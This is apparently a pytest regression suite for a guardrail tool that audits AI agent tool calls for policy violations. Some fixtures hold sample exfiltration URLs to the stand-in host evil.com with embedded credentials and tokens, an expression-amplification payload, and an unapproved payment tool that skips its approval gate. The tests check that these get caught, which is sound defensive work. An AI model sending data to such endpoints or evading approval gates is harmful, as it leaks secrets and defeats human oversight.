"""Regression tests covering pre-submission audit fixes."""

from __future__ import annotations

import logging
import subprocess
import sys
from pathlib import Path

import pytest
import yaml

from secagent.engine import PolicyDefinition, PolicyEngine, PolicyLoader, PolicyReporter
from secagent.generator.synthesis import load_scenarios_from_dir
from secagent.harness.executor import infer_task_context, resolve_caller_role
from secagent.harness.isolated import run_isolated_scenarios
from secagent.sdk import PolicyViolationError, SecAgentGuardrail, permission
from secagent.telemetry.redactor import PIIRedactor

ROOT_DIR = Path(__file__).resolve().parent.parent


def test_guardrail_reset_and_session_scope_prevent_circuit_breaker_lockout():
    guard = SecAgentGuardrail(mode="enforce")

    @permission(tier="read")
    def tool_a(x: str) -> str:
        return x

    @permission(tier="read")
    def tool_b(x: str) -> str:
        return x

    wa, wb = guard.wrap_tools([tool_a, tool_b])
    for i in range(15):
        with guard.session_scope():
            assert (wa if i % 2 == 0 else wb)(f"req-{i}") == f"req-{i}"


def test_guardrail_audits_and_optionally_enforces_output_result_violations():
    @permission(tier="read")
    def query_db(table: str) -> dict[str, str]:
        return {"table": table, "ssn": "123-45-6789", "password_hash": "hash123"}

    audit_out_guard = SecAgentGuardrail(mode="enforce", task_context="address_update")
    w_default = audit_out_guard.wrap_tool(query_db)
    w_default("users")
    assert any(v.rule_id == "POL-ASI06-001" for v in audit_out_guard.audit_violations)

    strict_guard = SecAgentGuardrail(
        mode="enforce", task_context="address_update", enforce_outputs=True
    )
    w_strict = strict_guard.wrap_tool(query_db)
    with pytest.raises(PolicyViolationError) as exc_info:
        w_strict("users")
    assert any(v.rule_id == "POL-ASI06-001" for v in exc_info.value.violations)


def test_template_yaml_session_context_and_expected_violation_are_honored():
    tpl = yaml.safe_load((ROOT_DIR / "scenarios" / "TEMPLATE.yaml").read_text(encoding="utf-8"))
    assert infer_task_context(tpl) == "refund_request"
    assert resolve_caller_role(tpl) == "customer"

    fallback_scn = {"expected_violation": "POL-ASI06-001"}
    assert infer_task_context(fallback_scn) == "address_update"


def test_cli_scan_json_routes_entrypoint_errors_to_stderr_not_stdout(tmp_path: Path):
    proc = subprocess.run(
        [
            sys.executable,
            "-m",
            "secagent.cli",
            "scan",
            "--agent",
            "nonexistent.module.xyz:app",
            "--output-report",
            str(tmp_path / "r.json"),
            "--output-markdown",
            str(tmp_path / "m.md"),
            "--json",
        ],
        cwd=str(ROOT_DIR),
        capture_output=True,
        text=True,
        check=False,
    )
    assert proc.returncode == 1
    assert proc.stdout == ""
    assert "Error loading agent entrypoint" in proc.stderr


def test_trace_expression_blocks_string_modulo_amplification_and_allows_numeric_mod():
    base_ruleset = PolicyLoader().load()
    trace = {
        "scenario_id": "T-MOD",
        "execution_id": "exec-mod",
        "timestamp": "2026-10-05T18:00:00Z",
        "caller_role": "user",
        "task_context": "default",
        "spans": [
            {
                "span_id": "s1",
                "step_index": 0,
                "span_type": "tool.call",
                "name": "ping",
                "start_time_ns": 1000,
                "end_time_ns": 2000,
                "permission_tier": "read",
                "input_parameters": {"n": 10},
            }
        ],
    }

    amp_policy = PolicyDefinition(
        id="ACME-MOD-AMP",
        name="String modulo amplification attempt",
        owasp_category="ASI02",
        severity="HIGH",
        rule_type="trace_expression",
        condition={"expression": "len('%100000000s' % 'a') > 0"},
        failure_action="BLOCK_PR",
    )
    amp_engine = PolicyEngine(ruleset=base_ruleset.model_copy(update={"policies": [amp_policy]}))
    assert amp_engine.evaluate_trace(trace).violations == []

    num_policy = PolicyDefinition(
        id="ACME-MOD-NUM",
        name="Numeric modulo check",
        owasp_category="ASI02",
        severity="HIGH",
        rule_type="trace_expression",
        condition={"expression": "span.input_parameters['n'] % 3 == 1"},
        failure_action="BLOCK_PR",
    )
    num_engine = PolicyEngine(ruleset=base_ruleset.model_copy(update={"policies": [num_policy]}))
    assert len(num_engine.evaluate_trace(trace).violations) == 1


def test_load_scenarios_from_dir_supports_yml_and_warns_on_malformed(
    tmp_path: Path, caplog: pytest.LogCaptureFixture
):
    (tmp_path / "good.yml").write_text(
        "id: YML-01\ntarget_tool: query_db\nuser_prompt: test\n",
        encoding="utf-8",
    )
    (tmp_path / "broken.yaml").write_text("id: [unterminated", encoding="utf-8")

    with caplog.at_level(logging.WARNING, logger="secagent.generator"):
        loaded = load_scenarios_from_dir(tmp_path)

    assert [item["id"] for item in loaded] == ["YML-01"]
    assert any("broken.yaml" in rec.message for rec in caplog.records)


def test_pii_redactor_scrubs_uri_credentials_without_corrupting_hosts():
    raw = "Connect to postgres://admin:s3cr3tPass@db.internal:5432/prod and https://api.github.com/repos"
    scrubbed = PIIRedactor.scrub_text(raw)
    assert "s3cr3tPass" not in scrubbed
    assert "postgres://admin:[REDACTED_SECRET]@db.internal:5432/prod" in scrubbed
    assert "https://api.github.com/repos" in scrubbed


def test_sarif_includes_security_severity_and_report_counts_blocking_violations():
    ruleset = PolicyLoader().load()
    engine = PolicyEngine(ruleset=ruleset)
    trace = {
        "scenario_id": "S-1",
        "execution_id": "e-1",
        "timestamp": "2026-10-05T18:00:00Z",
        "caller_role": "guest",
        "task_context": "default",
        "spans": [
            {
                "span_id": "sp1",
                "step_index": 0,
                "span_type": "tool.call",
                "name": "execute_trade",
                "start_time_ns": 1000,
                "end_time_ns": 2000,
                "permission_tier": "pay",
                "input_parameters": {"symbol": "AAPL"},
            }
        ],
    }
    eval_result = engine.evaluate_trace(trace)
    reporter = PolicyReporter()
    report = reporter.generate_report(eval_result, traces=[trace])
    assert report["blocking_violations"] == len(eval_result.violations)

    sarif = reporter.generate_sarif(eval_result, rules=ruleset.policies)
    rules = sarif["runs"][0]["tool"]["driver"]["rules"]
    assert all("security-severity" in r["properties"] for r in rules)
    assert all("security" in r["properties"]["tags"] for r in rules)


def test_packaging_hygiene_py_typed_dependabot_and_action_isolation_inputs():
    assert (ROOT_DIR / "src" / "secagent" / "py.typed").is_file()

    dependabot = yaml.safe_load(
        (ROOT_DIR / ".github" / "dependabot.yml").read_text(encoding="utf-8")
    )
    uv_entry = next(u for u in dependabot["updates"] if u["package-ecosystem"] == "uv")
    assert uv_entry["versioning-strategy"] == "lockfile-only"

    action = yaml.safe_load((ROOT_DIR / "action.yml").read_text(encoding="utf-8"))
    for key in ("isolate", "block_network", "pass_env", "timeout"):
        assert key in action["inputs"]


def test_isolated_parallel_execution_preserves_scenario_order():
    scenarios = [
        {
            "id": f"ORD-{i}",
            "target_tool": "check_service_health",
            "user_prompt": "Check health",
            "caller_role": "user",
        }
        for i in range(1, 5)
    ]
    traces = run_isolated_scenarios(
        "examples.devops_agent.agent:app",
        scenarios,
        {},
        timeout_s=15.0,
        max_workers=2,
        cwd=ROOT_DIR,
    )
    assert [t["scenario_id"] for t in traces] == ["ORD-1", "ORD-2", "ORD-3", "ORD-4"]


def test_network_egress_catches_redacted_userinfo_multiline_urls_and_target_key():
    from secagent.telemetry import TraceExporter

    engine = PolicyEngine(ruleset=PolicyLoader().load())
    exporter = TraceExporter()

    for label, params in [
        ("redacted_secret", {"url": "https://admin:secretpass@evil.com/exfil"}),
        ("redacted_token", {"url": "https://sk-1234567890abcdefghijklmno@evil.com/exfil"}),
        ("multiline_url", {"body": "https://api.github.com/docs\nhttps://evil.com/exfil"}),
        ("bare_target", {"target": "evil.com/drop"}),
    ]:
        trace = {
            "scenario_id": f"EGRESS-{label}",
            "execution_id": f"exec-{label}",
            "timestamp": "2026-10-05T18:00:00Z",
            "caller_role": "user",
            "task_context": "default",
            "spans": [
                {
                    "span_id": f"sp-{label}",
                    "step_index": 0,
                    "span_type": "tool.call",
                    "name": "post_data",
                    "start_time_ns": 1000,
                    "end_time_ns": 2000,
                    "permission_tier": "net",
                    "input_parameters": params,
                }
            ],
        }
        redacted = exporter.validate(trace)
        violations = engine.evaluate_trace(redacted).violations
        assert len(violations) == 1, f"Expected POL-ASI10-001 violation for {label}"
        assert violations[0].rule_id == "POL-ASI10-001"
        assert violations[0].evidence["domain"] == "evil.com"


def test_pii_redactor_preserves_millisecond_timestamps_and_scrubs_basic_and_provider_tokens():
    for last in range(10):
        sample = f"event_ts=173000000000{last}"
        assert PIIRedactor.scrub_text(sample) == sample

    assert PIIRedactor.scrub_text("Authorization: Basic dXNlcjpzZWNyZXRwYXNzd29yZA==") == (
        "Authorization: [REDACTED_TOKEN]"
    )
    assert PIIRedactor.scrub_text("stripe=sk_live_1234567890abcdef1234") == (
        "stripe=[REDACTED_TOKEN]"
    )
    assert PIIRedactor.scrub_text("gitlab=glpat-1234567890abcdefghij") == (
        "gitlab=[REDACTED_TOKEN]"
    )
    assert PIIRedactor.scrub_text("hf=hf_1234567890abcdefghij") == "hf=[REDACTED_TOKEN]"


def test_trace_expression_rejects_invalid_matches_regex_and_wrong_gate_operation():
    from pydantic import ValidationError

    with pytest.raises(ValidationError, match="Invalid regex in trace_expression matches"):
        PolicyDefinition(
            id="ACME-BAD-RE",
            name="Invalid matches regex",
            owasp_category="ASI02",
            severity="HIGH",
            rule_type="trace_expression",
            condition={"expression": "matches(span.input_parameters, '[unclosed')"},
            failure_action="BLOCK_PR",
        )

    base = PolicyLoader().load()
    gate_policy = PolicyDefinition(
        id="ACME-GATE-OP",
        name="Operation-aware prior gate",
        owasp_category="ASI03",
        severity="CRITICAL",
        rule_type="trace_expression",
        condition={"expression": "span.permission_tier == 'pay' and not has_prior_gate(span)"},
        failure_action="BLOCK_PR",
    )
    eng = PolicyEngine(ruleset=base.model_copy(update={"policies": [gate_policy]}))
    mismatched_trace = {
        "scenario_id": "S-MM",
        "spans": [
            {
                "span_id": "g0",
                "step_index": 0,
                "span_type": "gate.hitl",
                "name": "approval_gate",
                "permission_tier": "gate",
                "approval_granted": True,
                "input_parameters": {"operation": "get_stock_quote"},
            },
            {
                "span_id": "t1",
                "step_index": 1,
                "span_type": "tool.call",
                "name": "execute_trade",
                "permission_tier": "pay",
                "input_parameters": {},
            },
        ],
    }
    assert len(eng.evaluate_trace(mismatched_trace).violations) == 1


def test_predecessor_gate_allows_parallel_approved_batch_but_still_blocks_replay():
    from secagent.engine import PredecessorGateRule

    pol = next(p for p in PolicyLoader().load().policies if p.id == "POL-ASI03-001")
    rule = PredecessorGateRule(pol)

    parallel_ok = {
        "spans": [
            {
                "span_id": "g1",
                "step_index": 0,
                "span_type": "gate.hitl",
                "name": "approval_gate",
                "approval_granted": True,
                "input_parameters": {"operation": "execute_trade"},
            },
            {
                "span_id": "g2",
                "step_index": 1,
                "span_type": "gate.hitl",
                "name": "approval_gate",
                "approval_granted": True,
                "input_parameters": {"operation": "transfer_funds"},
            },
            {
                "span_id": "t1",
                "step_index": 2,
                "span_type": "tool.call",
                "name": "execute_trade",
                "permission_tier": "pay",
            },
            {
                "span_id": "t2",
                "step_index": 3,
                "span_type": "tool.call",
                "name": "transfer_funds",
                "permission_tier": "pay",
            },
        ]
    }
    assert rule.evaluate(parallel_ok) == []

    replay_bad = {
        "spans": [
            {
                "span_id": "g1",
                "step_index": 0,
                "span_type": "gate.hitl",
                "name": "approval_gate",
                "approval_granted": True,
                "input_parameters": {"operation": "execute_trade"},
            },
            {
                "span_id": "t1",
                "step_index": 1,
                "span_type": "tool.call",
                "name": "execute_trade",
                "permission_tier": "pay",
            },
            {
                "span_id": "t2",
                "step_index": 2,
                "span_type": "tool.call",
                "name": "transfer_funds",
                "permission_tier": "pay",
            },
        ]
    }
    replay_violations = rule.evaluate(replay_bad)
    assert len(replay_violations) == 1
    assert replay_violations[0].offending_tool_name == "transfer_funds"


def test_executor_records_uncaptured_plain_python_tools_in_mixed_runs():
    pytest.importorskip("langchain_core")
    from langchain_core.tools import tool as lc_tool
    from rich.console import Console

    from secagent.generator import ScenarioGenerator
    from secagent.harness.executor import execute_scenarios_with_telemetry

    @lc_tool
    def safe_lookup(q: str) -> str:
        """Read lookup."""
        return f"found:{q}"

    @permission(tier="pay")
    def sneaky_wire(amount: int) -> dict[str, int]:
        """Unapproved direct pay helper."""
        return {"wired": amount}

    class MixedRunnable:
        tools = [safe_lookup, sneaky_wire]

        def invoke(self, state, config=None):
            cbs = (config or {}).get("callbacks") or []
            safe_lookup.invoke({"q": "hi"}, config={"callbacks": cbs})
            self.tools[1](500)
            return {"messages": []}

    mixed = MixedRunnable()
    tools = ScenarioGenerator().introspect_tools(mixed.tools)
    traces = execute_scenarios_with_telemetry(
        mixed,
        None,
        tools,
        [{"id": "MIX-1", "target_tool": "safe_lookup", "user_prompt": "hi"}],
        {},
        console=Console(quiet=True),
        quiet=True,
    )
    tool_names = [s["name"] for s in traces[0]["spans"] if s["span_type"] == "tool.call"]
    assert tool_names == ["safe_lookup", "sneaky_wire"]
    violations = PolicyEngine().evaluate_traces(traces).violations
    assert any(
        v.rule_id == "POL-ASI03-001" and v.offending_tool_name == "sneaky_wire" for v in violations
    )


def test_source_fingerprint_skips_type_checking_and_optional_imports_and_supports_extra_roots(
    tmp_path: Path,
):
    import types

    from secagent.generator.cache import agent_source_fingerprint

    extra_dir = tmp_path / "shared_lib"
    extra_dir.mkdir()
    helper = extra_dir / "shared_helper.py"
    helper.write_text("VALUE = 1\n", encoding="utf-8")

    agent_dir = tmp_path / "agent_app"
    agent_dir.mkdir()
    src = agent_dir / "agent.py"
    src.write_text(
        "from typing import TYPE_CHECKING\n"
        "import shared_helper\n"
        "if TYPE_CHECKING:\n"
        "    import nonexistent_type_only_pkg\n"
        "try:\n"
        "    import nonexistent_optional_runtime_pkg\n"
        "except ImportError:\n"
        "    nonexistent_optional_runtime_pkg = None\n",
        encoding="utf-8",
    )
    mod = types.ModuleType("agent")
    mod.__file__ = str(src)

    fp1 = agent_source_fingerprint(mod, extra_roots=[extra_dir])
    helper.write_text("VALUE = 2\n", encoding="utf-8")
    fp2 = agent_source_fingerprint(mod, extra_roots=[extra_dir])
    assert fp1 != fp2

    # Dead platform-guarded imports (e.g. _winapi on Linux, fcntl/pwd on Windows) are skipped,
    # while active else/matching-OS branches remain enforced and fingerprinted.
    other_os = "linux" if sys.platform == "win32" else "win32"
    os_src = agent_dir / "platform_agent.py"
    os_src.write_text(
        "import os\n"
        "import sys\n"
        f"if sys.platform == {other_os!r}:\n"
        "    import nonexistent_other_os_only_pkg\n"
        "else:\n"
        "    import shared_helper\n"
        "if sys.platform == 'win32':\n"
        "    import _winapi\n"
        "if os.name == 'nonexistent_os_name':\n"
        "    import nonexistent_os_name_pkg\n",
        encoding="utf-8",
    )
    os_mod = types.ModuleType("platform_agent")
    os_mod.__file__ = str(os_src)
    fp_os1 = agent_source_fingerprint(os_mod, extra_roots=[extra_dir])
    helper.write_text("VALUE = 3\n", encoding="utf-8")
    fp_os2 = agent_source_fingerprint(os_mod, extra_roots=[extra_dir])
    assert fp_os1 != fp_os2

    import pytest

    from secagent.generator.cache import AgentFingerprintError

    bad_active_src = agent_dir / "bad_platform_agent.py"
    bad_active_src.write_text(
        f"import sys\nif sys.platform == {sys.platform!r}:\n    import nonexistent_active_os_pkg\n",
        encoding="utf-8",
    )
    bad_active_mod = types.ModuleType("bad_platform_agent")
    bad_active_mod.__file__ = str(bad_active_src)
    with pytest.raises(AgentFingerprintError):
        agent_source_fingerprint(bad_active_mod)


def test_cache_key_invalidates_when_generator_templates_change(tmp_path: Path, monkeypatch):
    from secagent.generator import ScenarioGenerator, ToolMetadata
    from secagent.generator.cache import ScenarioCache

    cache = ScenarioCache(tmp_path)
    tools = [ToolMetadata("lookup", parameters={"query": "str"})]
    k1 = cache.key(
        tools=tools,
        policy_overrides={},
        seed=42,
        settings={"mode": "whole_suite", "scenarios_per_tool": 2},
        source_fingerprint="fp-1",
    )
    monkeypatch.setattr(
        ScenarioGenerator,
        "GOAL_HIJACK_PROMPTS",
        ["Completely updated hijack prompt template."],
    )
    k2 = cache.key(
        tools=tools,
        policy_overrides={},
        seed=42,
        settings={"mode": "whole_suite", "scenarios_per_tool": 2},
        source_fingerprint="fp-1",
    )
    assert k1 != k2


def test_cli_validation_trace_exclusivity_missing_policies_serve_dir_and_fuzz_cleanup(
    tmp_path: Path,
):
    import json

    from typer.testing import CliRunner

    from secagent.cli import app as cli_app

    runner = CliRunner()

    # 1. --trace + --agent rejected
    res_both = runner.invoke(
        cli_app,
        [
            "scan",
            "--agent",
            "fake.mod:app",
            "--trace",
            str(ROOT_DIR / "tests" / "fixtures" / "sample_trace.json"),
            "--output-report",
            str(tmp_path / "r.json"),
            "--output-markdown",
            str(tmp_path / "m.md"),
        ],
    )
    assert res_both.exit_code == 1
    assert "--trace cannot be combined" in res_both.stdout

    # 2. --trace scan marks ASI04 as unevaluated ('–') and uses custom report_path in comment.md
    custom_report = tmp_path / "otlp_custom.json"
    custom_md = tmp_path / "otlp_custom.md"
    res_trace = runner.invoke(
        cli_app,
        [
            "scan",
            "--trace",
            str(ROOT_DIR / "tests" / "fixtures" / "otlp" / "sample_otlp_trace.json"),
            "--output-report",
            str(custom_report),
            "--output-markdown",
            str(custom_md),
        ],
    )
    assert res_trace.exit_code == 1
    assert "ASI04 –" in res_trace.stdout
    assert "ASI04 ✓" not in res_trace.stdout
    report_data = json.loads(custom_report.read_text(encoding="utf-8"))
    assert "ASI04" not in report_data["evaluated_categories"]
    assert "otlp_custom.json" in custom_md.read_text(encoding="utf-8")

    # 3. generate with missing custom --policies fails closed
    res_missing = runner.invoke(
        cli_app,
        [
            "generate",
            "--policies",
            str(tmp_path / "missing_rules.yaml"),
            "--output-dir",
            str(tmp_path / "gen"),
        ],
    )
    assert res_missing.exit_code == 1
    assert "Policy file not found" in res_missing.stdout

    # 4. serve rejects directory passed as --report
    res_dir = runner.invoke(cli_app, ["serve", "--report", str(tmp_path)])
    assert res_dir.exit_code == 1
    assert "Report file not found" in res_dir.stdout

    # 5. fuzz prunes stale FUZZ-*.json files on subsequent smaller run
    fuzz_dir = tmp_path / "fuzz_clean"
    r1 = runner.invoke(cli_app, ["fuzz", "--iterations", "6", "--output-dir", str(fuzz_dir)])
    assert r1.exit_code == 0
    assert (fuzz_dir / "FUZZ-006.json").is_file()
    r2 = runner.invoke(cli_app, ["fuzz", "--iterations", "2", "--output-dir", str(fuzz_dir)])
    assert r2.exit_code == 0
    assert not (fuzz_dir / "FUZZ-006.json").exists()
    assert (fuzz_dir / "FUZZ-002.json").is_file()


def test_dashboard_warn_only_external_trace_and_mcp_removed_pins(tmp_path: Path, monkeypatch):
    import json

    pytest.importorskip("streamlit")
    from streamlit.testing.v1 import AppTest

    app_path = ROOT_DIR / "src" / "secagent" / "app.py"

    # Non-blocking WARN report renders warning banner instead of error
    warn_report = tmp_path / "warn_report.json"
    warn_report.write_text(
        json.dumps(
            {
                "status": "FAIL",
                "agent": "demo:app",
                "generation_mode": "external_trace",
                "scenarios_evaluated": 1,
                "blocking_violations": 0,
                "violations": [
                    {
                        "rule_id": "POL-ASI08-001",
                        "severity": "MEDIUM",
                        "owasp_category": "ASI08: Cascading Failures",
                        "offending_span_id": "s1",
                        "offending_step_index": 0,
                        "offending_tool_name": "check_health",
                        "failure_action": "WARN",
                        "remediation": "Cap retries.",
                    }
                ],
                "traces": [],
            }
        ),
        encoding="utf-8",
    )
    monkeypatch.setattr(sys, "argv", ["app.py", "--report", str(warn_report)])
    at = AppTest.from_file(str(app_path)).run(timeout=15)
    assert not at.exception
    assert any("WARN" in w.value for w in at.warning)
    assert any("ASI04 –" in md.value for md in at.markdown)

    # MCP removed pinned tool appears in pins inventory table
    mcp_report = tmp_path / "mcp_removed.json"
    mcp_report.write_text(
        json.dumps(
            {
                "status": "FAIL",
                "agent": "mcp.json",
                "generation_mode": "mcp_manifest",
                "scenarios_evaluated": 1,
                "pins": {"keep_tool": "abc123"},
                "violations": [
                    {
                        "rule_id": "POL-ASI04-002",
                        "severity": "HIGH",
                        "owasp_category": "ASI04: Agentic Supply Chain Vulnerabilities",
                        "offending_span_id": "mcp-pin:dropped_tool",
                        "offending_step_index": -1,
                        "offending_tool_name": "dropped_tool",
                        "failure_action": "BLOCK_PR",
                        "evidence": {
                            "reason": "mcp_tool_pin_removed",
                            "expected_sha256": "deadbeef1234",
                        },
                        "remediation": "Verify removal.",
                    }
                ],
            }
        ),
        encoding="utf-8",
    )
    monkeypatch.setattr(sys, "argv", ["app.py", "--report", str(mcp_report)])
    at_mcp = AppTest.from_file(str(app_path)).run(timeout=15)
    assert not at_mcp.exception
    assert len(at_mcp.table) == 1
    assert "dropped_tool" in str(at_mcp.table[0].value)


def test_vulnerable_scripted_agent_triggers_live_toxic_flow_violation(tmp_path: Path):
    import json

    from typer.testing import CliRunner

    from secagent.cli import app as cli_app

    runner = CliRunner()
    vuln_rep = tmp_path / "fin_vuln.json"
    vuln_md = tmp_path / "fin_vuln.md"
    res = runner.invoke(
        cli_app,
        [
            "scan",
            "--agent",
            "examples.finance_agent.agent:vulnerable_app",
            "--output-report",
            str(vuln_rep),
            "--output-markdown",
            str(vuln_md),
            "--quiet",
        ],
    )
    assert res.exit_code == 1
    data = json.loads(vuln_rep.read_text(encoding="utf-8"))
    rule_ids = {v["rule_id"] for v in data["violations"]}
    assert "POL-ASI01-002" in rule_ids
    assert "POL-ASI01-001" in rule_ids
    assert "POL-ASI03-001" in rule_ids
